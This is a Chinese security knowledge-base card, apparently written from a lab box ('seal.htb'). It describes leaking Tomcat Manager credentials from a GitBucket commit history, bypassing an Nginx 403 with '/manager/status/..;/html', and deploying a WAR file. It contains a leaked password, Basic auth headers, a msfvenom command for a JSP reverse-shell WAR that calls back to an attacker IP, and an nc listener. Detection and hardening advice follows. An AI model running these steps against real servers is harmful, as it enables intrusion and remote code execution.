---
id: web-java-component-tomcat-manager-status-semicolon-proxy-bypass-gitbucket-leak
title: Git 仓库提交历史泄露 Tomcat Manager 凭据 + /manager/status/..;/html 绕过反代 403 部署 WAR
type: scenario
domain: web
path: web/java/component/tomcat
technique: gitbucket-leak-tomcat-manager-semicolon-proxy-bypass-war-deploy
aliases:
- GitBucket 提交历史泄露 tomcat-users.xml
- manager/status/..;/html
- Tomcat 反代 403 绕过
- ..;/ 进入 manager
- WAR 部署 getshell
- 自注册 Git 服务翻提交
tags:
- tomcat
- manager
- gitbucket
- credential-leak
- path-traversal
- semicolon
- nginx
- war-deploy
- reverse-proxy
- java
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V848
  verified_at: '2026-11-16T06:45:10+08:00'
  notes: '已对照原文与全部61图核对（图27-43）：图30/31 GitBucket 自注册与 root/seal_market 仓库、图34 tomcat/ 目录、图35 提交 971f3aa 的 tomcat-users.xml diff 泄露 tomcat:42MrHBf*z8{Z%（manager-gui,admin-gui）、图36/37 /manager/status Basic 认证成功（Tomcat 9.0.31）、图38 /manager/html 403、图39 /manager/status/..;/html 进入 Manager、图40 POST /manager/html/upload;jsessionid=... 上传 shell.war 返回200、图43 访问 /shell/ 回连 uid=997(tomcat) 均一致；PoC 中 Authorization base64 已重算校验为 dG9tY2F0OjQyTXJIQmYqejh7WiU=。dedup_review 成立：与弱口令 WAR 部署卡的入口(弱口令爆破 vs 仓库历史泄露)及 403 绕过不同，与 # 文件名上下文卡方向相反；dup-scan 无 pair。Tomcat 9.0.31 仅为目标环境版本，未填 affected_versions（卡内已备注）。未验证点：未复跑。'
---

## 一句话结论

内部 GitBucket 允许自注册，公开仓库 `root/seal_market` 的提交历史 diff 直接泄露了 `tomcat-users.xml` 的明文口令（`tomcat:42MrHBf*z8{Z%`，带 `manager-gui,admin-gui` 角色）；前置 Nginx 对 `/manager/html` 返回 403，但请求 `/manager/status/..;/html` 经 Tomcat 归一化后落到 `/manager/html`，成功打开 Web 管理页并上传 WAR，访问 `/shell/` 即得到 tomcat 用户的反向 shell。

## 原理

- **提交历史是凭据泄露面**：代码仓库的每次提交都会保留当时的文件内容与 diff；只要 `tomcat-users.xml` 以明文口令被提交过一次，之后即便再改，历史提交里仍可读到。本例直接在 `tomcat-users.xml` 的变更行里看到 `<user username="tomcat" password="42MrHBf*z8{Z%" roles="manager-gui,admin-gui"/>`。
- **自注册 + 公开仓库降低门槛**：GitBucket 允许注册普通账号，`root/seal_market` 为公开仓库，注册后即可浏览文件、commit 与 diff，无需任何仓库权限。
- **Manager 角色即部署权限**：`manager-gui` 允许访问 HTML 管理页，`admin-gui` 进一步允许管理应用；拥有这两个角色就能上传 WAR。
- **反代与容器的路径语义不一致**：Nginx 按原始 URI 做精确/前缀匹配，`/manager/status/..;/html` 不匹配它对 `/manager/html` 的拦截规则；Tomcat 在路由前把分号后的内容当作 path parameter 丢弃并归一化 `..`，`/manager/status/..` 归约为 `/manager`，最终命中 `/manager/html`。因此同一请求“在 Nginx 眼里是另一条路径，在 Tomcat 眼里是受保护路径”。
- **WAR 部署即 RCE**：WAR 本质是 zip，Tomcat 解包并注册 context，war 内 JSP 由 Jasper 编译执行；`msfvenom -f war` 生成的 JSP 反弹 shell 上传后访问 context 即触发。
- **为什么成立**：凭据泄露（仓库历史）+ 高权限角色 + 反代路径校验未归一化 + WAR 部署开放，四个条件同时满足。

## 触发条件

- 目标内部部署 GitBucket/GitLab 等代码托管服务，允许自注册或存在可读公开仓库，历史提交含明文凭据（如 `tomcat-users.xml`）。
- Tomcat Manager 用户带 `manager-gui`/`admin-gui` 角色，且口令与泄露一致（未轮换）。
- 前置 Nginx/网关只按原始 URI 限制 `/manager/html`，未阻止 `..;/` 等归一化变体。
- Manager 的 WAR 部署可用（`autoDeploy`/deploy 开启），且上传后路径可被外部访问。

## 利用步骤

1. 端口扫描发现 8080（GitBucket）与 443（Nginx 商城）。在 GitBucket 自注册账号并登录，浏览 `root/seal_market` 仓库，进入 `tomcat/` 目录与最近提交。
2. 打开 "Updating tomcat configuration" 提交（`971f3aa...`），在 `tomcat/tomcat-users.xml` 的 diff 中读到明文口令 `tomcat:42MrHBf*z8{Z%`（角色 `manager-gui,admin-gui`）。
3. 访问 `https://<host>/manager/status`，弹出 Tomcat Manager Basic 认证，输入泄露凭据登录成功（可看到 Tomcat 版本与内存信息）。
4. 访问 `https://<host>/manager/html` 返回 403；改为 `https://<host>/manager/status/..;/html`，成功打开 Tomcat Web Application Manager 页面。
5. 生成 WAR：`msfvenom -p java/jsp_shell_reverse_tcp LHOST=<攻击机> LPORT=6666 -f war -o shell.war`；在管理页 WAR upload 上传（抓包可见 `POST /manager/html/upload;jsessionid=...`，返回 200）。
6. 攻击机 `nc -lvvp 6666`，访问 `https://<host>/shell/`，收到回连并 `id` 确认 `uid=997(tomcat)`。

## PoC

```text
# 泄露的 tomcat-users.xml 关键行（历史提交 diff）
<user username="tomcat" password="42MrHBf*z8{Z%" roles="manager-gui,admin-gui"/>
```

```http
GET /manager/status HTTP/1.1
Host: seal.htb
Authorization: Basic dG9tY2F0OjQyTXJIQmYqejh7WiU=
```

```http
# /manager/html 被反代 403 后的归一化绕过
GET /manager/status/..;/html HTTP/1.1
Host: seal.htb
Authorization: Basic dG9tY2F0OjQyTXJIQmYqejh7WiU=
```

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.16.46 LPORT=6666 -f war -o shell.war
# 管理页上传 shell.war（或抓包改写 POST /manager/html/upload;jsessionid=...）
nc -lvvp 6666
# 浏览器访问 https://seal.htb/shell/
```

## 变体与关联

- 与 [[web-java-component-tomcat-manager-basic-weak-auth-war-deploy]] 的对比：同属 Manager + WAR 部署 sink；该卡入口是弱口令爆破，本卡入口是 Git 仓库历史泄露凭据，并新增 `/manager/status/..;/html` 反代 403 绕过与 `;jsessionid` 上传路径细节，触发条件与 PoC 明显不同，故独立成卡。
- 与 [[web-java-component-tomcat-war-hash-context-mapping-proxy-bypass]] 的对比：该卡解决「WAR 部署后应用路径被反代拦住」，用 `manager#app.war` 把 context 放进 `/manager/` 前缀；本卡解决「管理页本身被反代 403」，用 `..;/` 归一化进入 Manager，方向相反。
- 变体：`..;/` 还有 `/manager/html/..;/`、`/manager/status/..;/html`、双重 URL 编码、`..;/` 与 `;` 参数组合等写法，按 Tomcat 版本与反代规则实测；凭据来源可换成 `.git` 目录、备份文件、CI 日志、配置仓库。
- 边界：Tomcat 对 `;` 路径参数处理随版本变化、Nginx 做了路径归一化或严格白名单、Manager 角色无部署权限、泄露口令已轮换时失效。

## 检测与防御

- 凭据治理：仓库历史中的秘密必须轮换而不是只删文件；用 secret scanning 扫描历史提交；禁止自注册与敏感仓库公开。
- Manager 加固：生产环境移除 `webapps/manager` 与 `host-manager`；确需保留时强口令、仅内网/堡垒机访问、最小角色。
- 反代加固：不要只按原始 URI 做黑名单，先归一化（处理 `;`、`.`、`..`、编码）再匹配；对 `/manager/` 路径做严格白名单并拒绝矩阵参数变体。
- 检测：访问日志中出现 `/manager/status/..;/html`、`..;/`、`;jsessionid` 等异常路径；Git 服务出现新注册账号后立即浏览敏感仓库；随后出现 WAR 上传与新增 context。

## 备注

原文目标为 Tomcat 9.0.31（管理页显示），此处仅作环境说明，不作为受影响版本区间。
